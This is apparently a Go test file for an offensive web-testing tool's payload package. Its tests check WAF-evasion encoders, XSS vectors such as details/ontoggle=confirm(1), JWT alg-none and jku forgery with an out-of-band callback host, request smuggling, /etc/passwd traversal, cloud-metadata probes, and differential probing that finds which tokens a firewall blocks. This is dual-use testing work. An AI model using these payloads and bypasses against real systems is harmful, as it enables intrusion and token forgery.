package payload

import (
	"encoding/base64"
	"net/http"
	"strings"
	"testing"
)

func TestTransformWebPayloadNewEncoders(t *testing.T) {
	if got := TransformWebPayload(`"><img=1>`, "json_unicode"); !strings.Contains(got, `\u003cimg\u003d1\u003e`) {
		t.Fatalf("unexpected json_unicode output: %q", got)
	}
	if got := TransformWebPayload("ab", "js_unicode"); got != `\u0061\u0062` {
		t.Fatalf("unexpected js_unicode output: %q", got)
	}
	if got := TransformWebPayload("UNION SELECT 1", "sql_versioned"); !strings.Contains(got, "/*!50000UNION*//**/") {
		t.Fatalf("unexpected sql_versioned output: %q", got)
	}
	if got := TransformWebPayload("/etc/passwd", "overlong_utf8"); got != "%c0%afetc%c0%afpasswd" {
		t.Fatalf("unexpected overlong_utf8 output: %q", got)
	}
	bom := TransformWebPayload("<a/>", "utf16be_bom")
	if len(bom) != 2+2*4 || bom[0] != 0xFE || bom[1] != 0xFF {
		t.Fatalf("unexpected utf16be_bom header/len: %x", bom)
	}
}

func TestSynthesizeAdaptivePayloadsAllDomains(t *testing.T) {
	domains := []struct {
		cls string
		ctx string
		sub string
	}{
		{"xss", "css_style", "ontoggle"},
		{"graphql", "graphql", "__schema"},
		{"jwt", "jwt", "eyJhbGciOiJub25l"},
		{"grpc", "grpc", "grpc-metadata"},
		{"smuggling", "raw_http", "Transfer-Encoding"},
		{"cloud_metadata", "cloud", "169.254.169.254"},
		{"k8s_rbac", "k8s", "SelfSubjectAccessReview"},
		{"cicd", "yaml", "pull_request_target"},
		{"firebase_baas", "baas", "shallow=true"},
		{"android_intent", "adb", "am start"},
		{"android_provider", "adb", "content query"},
		{"android_webview", "webview", "file:///"},
		{"android_frida", "frida", "TrustManagerImpl"},
	}
	for _, tc := range domains {
		cands := SynthesizeAdaptivePayloads(AdaptiveSpec{
			VulnClass:   tc.cls,
			Context:     tc.ctx,
			WAFVendor:   "generic",
			TargetHost:  "target.example",
			CallbackURL: "https://oast.example/cb",
		})
		if len(cands) == 0 {
			t.Fatalf("expected candidates for %s/%s", tc.cls, tc.ctx)
		}
		joined := ""
		for _, c := range cands {
			joined += c.Payload + "\n"
			if tc.cls == "jwt" && strings.Count(c.Payload, ".") == 2 {
				parts := strings.Split(c.Payload, ".")
				if hdr, err := base64.RawURLEncoding.DecodeString(parts[0]); err == nil {
					joined += string(hdr) + "\n"
				}
			}
		}
		if !strings.Contains(joined, tc.sub) {
			t.Errorf("%s expected substring %q in payloads, got:\n%s", tc.cls, tc.sub, joined)
		}
	}
}

func TestAnalyzeBypassResponsesIsolatesBlockedKeywords(t *testing.T) {
	probes := BuildDifferentialProbeSet("web", "xss", "1", "n1")
	if len(probes) < 8 {
		t.Fatalf("expected >=8 XSS differential probes, got %d", len(probes))
	}

	var results []ProbeResult
	var base ProbeResult
	for _, p := range probes {
		pr := ProbeResult{Probe: p}
		switch p.TokenTested {
		case "<script>", "onerror=":
			pr.StatusCode = http.StatusForbidden
			pr.BlockedByWAF = true
			pr.WAFVendor = "revproxy_gw"
			pr.BodySnippet = "Zugriff verweigert"
		default:
			pr.StatusCode = http.StatusOK
			pr.ReflectedRaw = true
			pr.ReflectedHTML = true
		}
		if p.Layer == "baseline" {
			base = pr
		}
		results = append(results, pr)
	}

	rep := AnalyzeBypassResponses("web", "xss", base, results, "script-src 'self' 'unsafe-inline'")
	if !rep.BypassDiscovered {
		t.Fatalf("expected BypassDiscovered=true when <details ontoggle> passes with 200")
	}
	if rep.DetectedWAF != "revproxy_gw" {
		t.Fatalf("expected DetectedWAF=revproxy_gw, got %q", rep.DetectedWAF)
	}
	if len(rep.BlockedTokens) != 2 {
		t.Fatalf("expected 2 blocked tokens (<script>, onerror=), got %v", rep.BlockedTokens)
	}
	if len(rep.RecommendedPayloads) == 0 {
		t.Fatalf("expected synthesized adaptive payloads in report")
	}
	if len(rep.WinningBypasses) == 0 {
		t.Fatalf("expected WinningBypasses to capture passing differential layers")
	}
}

func TestTransformWebPayloadExtendedDeepEncoders(t *testing.T) {
	if got := TransformWebPayload("<a=1>", "css_hex"); !strings.Contains(got, `\3c a\3d 1\3e `) {
		t.Fatalf("unexpected css_hex: %q", got)
	}
	if got := TransformWebPayload("AB", "js_fromcharcode"); got != "String.fromCharCode(65,66)" {
		t.Fatalf("unexpected js_fromcharcode: %q", got)
	}
	if got := TransformWebPayload("A", "js_octal"); got != `\101` {
		t.Fatalf("unexpected js_octal: %q", got)
	}
	if got := TransformWebPayload("admin", "sql_hex"); got != "0x61646d696e" {
		t.Fatalf("unexpected sql_hex: %q", got)
	}
	if got := TransformWebPayload("AB", "sql_char"); got != "CHAR(65,66)" {
		t.Fatalf("unexpected sql_char: %q", got)
	}
	if got := TransformWebPayload("ab", "url_full_hex"); got != "%61%62" {
		t.Fatalf("unexpected url_full_hex: %q", got)
	}
	if got := TransformWebPayload("a b", "whitespace_tab_nl"); got != "a%09b" {
		t.Fatalf("unexpected whitespace_tab_nl: %q", got)
	}
	if got := TransformWebPayload("/admin/users", "path_semicolon"); got != "/..;/admin/..;/users" {
		t.Fatalf("unexpected path_semicolon: %q", got)
	}
}

func TestSynthesizeAdaptivePayloadsConstraintFilterAndMultiDomainProbes(t *testing.T) {
	cands := SynthesizeAdaptivePayloads(AdaptiveSpec{
		VulnClass:     "xss",
		Context:       "html_text",
		BlockedTokens: []string{"<script>", "onerror="},
	})
	if len(cands) < 4 {
		t.Fatalf("expected >=4 XSS candidates, got %d", len(cands))
	}
	if !cands[0].ConstraintsMet {
		t.Fatalf("expected highest-ranked XSS candidate to satisfy constraints, got %+v", cands[0])
	}
	seenViolationLast := false
	for _, c := range cands {
		low := strings.ToLower(c.Payload)
		hasBlocked := strings.Contains(low, "<script>") || strings.Contains(low, "onerror=")
		if hasBlocked && c.ConstraintsMet {
			t.Errorf("candidate with blocked token marked ConstraintsMet=true: %+v", c)
		}
		if !c.ConstraintsMet {
			seenViolationLast = true
		} else if seenViolationLast {
			t.Errorf("expected ConstraintsMet=true candidates to sort strictly before false ones")
		}
	}

	// Verify traversal/cmdi/graphql/jwt differential probes + adaptive_bypass layer win capture
	for _, cls := range []string{"traversal", "cmdi", "graphql", "jwt"} {
		ps := BuildDifferentialProbeSet("web", cls, "1", "nn")
		if len(ps) < 3 {
			t.Errorf("%s expected >=3 differential probes, got %d", cls, len(ps))
		}
	}

	adapRes := AnalyzeBypassResponses("web", "xss", ProbeResult{}, []ProbeResult{
		{
			Probe:      DifferentialProbe{ID: "wave1_0", Layer: "adaptive_bypass", TokenTested: "html_details_slash_ontoggle", Method: "POST", ParamIn: "json", ContentType: "application/json", Payload: `"><details/open/ontoggle=confirm(1)>`},
			StatusCode: 200,
			ReflectedRaw: true,
		},
		{
			Probe:      DifferentialProbe{ID: "post_form_alt", Layer: "transport", TokenTested: "POST_form", Method: "POST", ParamIn: "form", ContentType: "application/x-www-form-urlencoded", Payload: "x"},
			StatusCode: 200,
		},
	}, "")
	if !adapRes.BypassDiscovered || len(adapRes.WinningBypasses) != 2 {
		t.Fatalf("expected adaptive_bypass + transport to populate WinningBypasses(2), got discovered=%v wins=%+v", adapRes.BypassDiscovered, adapRes.WinningBypasses)
	}
}

func TestZeroHardcodingAtomicProbesConstraintsAndCryptoSigning(t *testing.T) {
	// 1. Atomic profiler discovers char + transport boundaries without static exploit tables.
	atomicProbes := BuildAtomicConstraintProbes("1", "axtest")
	if len(atomicProbes) < 8 {
		t.Fatalf("expected >=8 atomic probes, got %d", len(atomicProbes))
	}
	hasHTTPFraming := false
	for _, p := range atomicProbes {
		if p.ParamIn == "multipart" || p.ParamIn == "hpp" || p.Framing != "" {
			hasHTTPFraming = true
			break
		}
	}
	if !hasHTTPFraming {
		t.Fatalf("expected atomic probes to cover HTTP transport framings (multipart/hpp/framing)")
	}

	// 2. Dynamic transform track selection responds to blocked tokens without hardcoded lists.
	tracks := SelectAdaptiveTransformTracks([]string{"<", "'", " "}, `()"`, "sqli")
	if len(tracks) == 0 {
		t.Fatalf("expected non-empty transform tracks")
	}

	// 3. SurvivingChars constraint enforcement & procedural MutateForConstraints.
	muts := MutateForConstraints([]string{"<script>alert(1)</script>"}, AdaptiveSpec{
		VulnClass:      "xss",
		BlockedTokens:  []string{"<script>"},
		SurvivingChars: `<>"=()`,
	})
	if len(muts) == 0 {
		t.Fatalf("expected constraint mutations from MutateForConstraints")
	}
	strict := SynthesizeAdaptivePayloads(AdaptiveSpec{
		VulnClass:      "xss",
		SurvivingChars: "abc",
	})
	for _, c := range strict {
		if strings.ContainsAny(c.Payload, "<>\"'();`") && c.ConstraintsMet {
			t.Fatalf("candidate violating SurvivingChars=\"abc\" marked ConstraintsMet=true: %+v", c)
		}
	}

	// 4. Deterministic crypto/HMAC signing transforms for APIs & mobile requests.
	shaOut := TransformWebPayload("artex", "sha256_hex")
	if len(shaOut) != 64 {
		t.Fatalf("unexpected sha256_hex length %d: %q", len(shaOut), shaOut)
	}
	hmacOut := TransformWebPayload("payload", "hmac_sha256:secret")
	if len(hmacOut) != 64 || hmacOut == shaOut {
		t.Fatalf("unexpected hmac_sha256 output: %q", hmacOut)
	}
	if got := TransformWebPayload("a&b", "xml_entity_hex"); !strings.Contains(got, "&#x") {
		t.Fatalf("unexpected xml_entity_hex output: %q", got)
	}
	if len(SupportedWebEncoders()) < 10 || len(SupportedWrapModes()) < 4 {
		t.Fatalf("expected populated SupportedWebEncoders & SupportedWrapModes")
	}
}

func TestSynthesizeAdaptivePayloadsExpandedVectors(t *testing.T) {
	cases := []struct {
		cls      string
		expected []string
	}{
		{"smuggling", []string{"Content-Length: 4\r\nTransfer-Encoding: chunked", "H2.CL", "H2.TE", "xchunked"}},
		{"prototype_pollution", []string{"__proto__.artexPp", "constructor.prototype.artexPp", `"constructor":{"prototype":`}},
		{"jwt", []string{
			base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"None","typ":"JWT"}`)),
			"eyJhbGciOiJub25l",
			base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","kid":"n77","n":"sXch3q9","e":"AQAB"}}`)),
			"dev/null",
			base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"RS256","typ":"JWT","jku":"https://oast.live.test/cb/.well-known/jwks.json"}`)),
		}},
		{"graphql", []string{"__schema", `[{"query":"{__typename}"}`, "...F", "directives"}},
		{"race_condition", []string{"h2_single_packet_sync", "h1_last_byte_sync", "toctou_idempotency", "state_transition_window"}},
	}
	for _, tc := range cases {
		cands := SynthesizeAdaptivePayloads(AdaptiveSpec{
			VulnClass:   tc.cls,
			TargetHost:  "app.example",
			CallbackURL: "https://oast.live.test/cb",
			Nonce:       "n77",
		})
		joined := ""
		for _, c := range cands {
			joined += c.Payload + "\n"
			if tc.cls == "jwt" && strings.Count(c.Payload, ".") == 2 {
				parts := strings.Split(c.Payload, ".")
				if hdr, err := base64.RawURLEncoding.DecodeString(parts[0]); err == nil {
					joined += string(hdr) + "\n"
				}
			}
		}
		for _, sub := range tc.expected {
			if !strings.Contains(joined, sub) {
				t.Errorf("%s missing expected vector substring %q in:\n%s", tc.cls, sub, joined)
			}
		}
	}
}

func TestDetectXSSContextFullTagAndAttrInspection(t *testing.T) {
	bodyAttr := `<input type="text" value="very long prefix before MARKER and more text beyond twelve bytes '()">`
	ctx, surv := DetectXSSContext(bodyAttr, "MARKER")
	if ctx != "html_attr_dq" {
		t.Fatalf("expected html_attr_dq, got %q", ctx)
	}
	if !strings.Contains(surv, "'") || !strings.Contains(surv, "(") || !strings.Contains(surv, ">") {
		t.Fatalf("expected full tag inspection past 12 bytes to capture ', (, >; got %q", surv)
	}

	bodyURI := `<a href="https://trusted.example/redirect?next=MARKER&ok=1">`
	ctxURI, _ := DetectXSSContext(bodyURI, "MARKER")
	if ctxURI != "uri_attr" {
		t.Fatalf("expected uri_attr for long href value, got %q", ctxURI)
	}

	bodyStyle := `<div style="color:red;background:url(MARKER)">`
	ctxStyle, _ := DetectXSSContext(bodyStyle, "MARKER")
	if ctxStyle != "css_style" {
		t.Fatalf("expected css_style, got %q", ctxStyle)
	}
}

func TestAttrTagCloseInputOnfocusNonceAndRandomNonce(t *testing.T) {
	cands := SynthesizeAdaptivePayloads(AdaptiveSpec{
		VulnClass: "xss",
		Context:   "html_attr_dq",
		Nonce:     "custom99",
	})
	found := false
	for _, c := range cands {
		if c.Technique == "attr_tag_close_input_onfocus" {
			found = true
			wantB64 := base64.StdEncoding.EncodeToString([]byte(`document.title="custom99"`))
			if !strings.Contains(c.Payload, wantB64) {
				t.Fatalf("expected parameterized atob(%q) in %s", wantB64, c.Payload)
			}
		}
	}
	if !found {
		t.Fatal("missing attr_tag_close_input_onfocus candidate")
	}

	// Random nonces via crypto/rand when Nonce is empty, with deterministic test override support
	a := SynthesizeAdaptivePayloads(AdaptiveSpec{VulnClass: "xss", Context: "html_text"})
	b := SynthesizeAdaptivePayloads(AdaptiveSpec{VulnClass: "xss", Context: "html_text"})
	if a[0].Payload == b[0].Payload {
		t.Fatalf("expected distinct crypto/rand nonces across empty-Nonce calls, got %q", a[0].Payload)
	}

	origGen := nonceGenerator
	t.Cleanup(func() { nonceGenerator = origGen })
	nonceGenerator = func() string { return "det42" }
	det := SynthesizeAdaptivePayloads(AdaptiveSpec{VulnClass: "xss", Context: "html_text"})
	if !strings.Contains(det[0].Payload, "det42") {
		t.Fatalf("expected deterministic nonce override det42, got %q", det[0].Payload)
	}
}

func TestLiveOASTCallbackReplacesInvalidPlaceholders(t *testing.T) {
	for _, cls := range []string{"xss", "deserialization", "cors", "websocket", "jwt", "android_intent", "android_webview"} {
		cands := SynthesizeAdaptivePayloads(AdaptiveSpec{
			VulnClass:   cls,
			Context:     "html_text",
			WAFVendor:   "generic",
			CSPHeader:   "script-src 'nonce-abc'",
			TargetHost:  "target.example",
			CallbackURL: "https://oast.live.test/cb1",
			Nonce:       "n1",
		})
		joined := ""
		for _, c := range cands {
			joined += c.Payload + "\n"
			if cls == "jwt" && strings.Count(c.Payload, ".") == 2 {
				parts := strings.Split(c.Payload, ".")
				if hdr, err := base64.RawURLEncoding.DecodeString(parts[0]); err == nil {
					joined += string(hdr) + "\n"
				}
			}
		}
		if strings.Contains(joined, ".invalid") || strings.Contains(joined, "evil.example") {
			t.Errorf("%s still emitted placeholder domain when live CallbackURL was provided:\n%s", cls, joined)
		}
		if !strings.Contains(joined, "oast.live.test") {
			t.Errorf("%s did not inject live OAST host oast.live.test:\n%s", cls, joined)
		}
	}
}

func TestMutateForConstraintsCaseInsensitiveAndNoTrackCap(t *testing.T) {
	muts := MutateForConstraints([]string{"<SCRIPT>alert(1)</SCRIPT>"}, AdaptiveSpec{
		VulnClass:      "xss",
		BlockedTokens:  []string{"<script>", "(", `"`},
		SurvivingChars: "'`",
	})
	hasNested := false
	encTracks := 0
	for _, m := range muts {
		if m.Technique == "procedural_nested_strip_evasion" && strings.Contains(m.Payload, "<SCR<SCRIPT>IPT>") {
			hasNested = true
		}
		if strings.HasPrefix(m.Technique, "procedural_enc_") {
			encTracks++
		}
	}
	if !hasNested {
		t.Fatalf("expected case-insensitive nested strip evasion on <SCRIPT>, got %+v", muts)
	}
	if encTracks <= 4 {
		t.Fatalf("expected > 4 transform tracks without ti>=4 cap, got %d", encTracks)
	}
}

func TestBypassOracleFeedsSurvivingCharsAndFramingsToMutateForConstraints(t *testing.T) {
	atomicProbes := BuildAtomicConstraintProbes("1", "t1")
	var results []ProbeResult
	var base ProbeResult
	for _, p := range atomicProbes {
		pr := ProbeResult{Probe: p}
		switch {
		case p.Layer == "baseline":
			pr.StatusCode = http.StatusOK
			base = pr
		case p.TokenTested == `"` || p.TokenTested == `<` || p.TokenTested == `>` || p.TokenTested == `(` || p.TokenTested == `)`:
			pr.StatusCode = http.StatusForbidden
			pr.BlockedByWAF = true
		case p.TokenTested == `'` || p.TokenTested == "`" || p.TokenTested == "POST_json":
			pr.StatusCode = http.StatusOK
			pr.ReflectedRaw = true
		default:
			pr.StatusCode = http.StatusForbidden
			pr.BlockedByWAF = true
		}
		results = append(results, pr)
	}
	rep := AnalyzeBypassResponses("web", "xss", base, results, "")
	if strings.Contains(rep.SurvivingChars, "POST") {
		t.Fatalf("SurvivingChars must only contain atomic delimiters, not framing labels: %q", rep.SurvivingChars)
	}
	if !strings.Contains(rep.SurvivingChars, `'`) || !strings.Contains(rep.SurvivingChars, "`") {
		t.Fatalf("expected SurvivingChars to include ' and `, got %q", rep.SurvivingChars)
	}
	if len(rep.SurvivingFramings) == 0 || rep.SurvivingFramings[0] != "json" {
		t.Fatalf("expected SurvivingFramings to include json, got %v", rep.SurvivingFramings)
	}
	hasFramingMut := false
	for _, c := range rep.RecommendedPayloads {
		if strings.Contains(c.Technique, "procedural_framing_json_unicode") || strings.Contains(c.Technique, "procedural_surv_") {
			hasFramingMut = true
			break
		}
	}
	if !hasFramingMut {
		t.Fatalf("expected BypassOracle to feed surviving chars/framings into MutateForConstraints, got %+v", rep.RecommendedPayloads)
	}
}
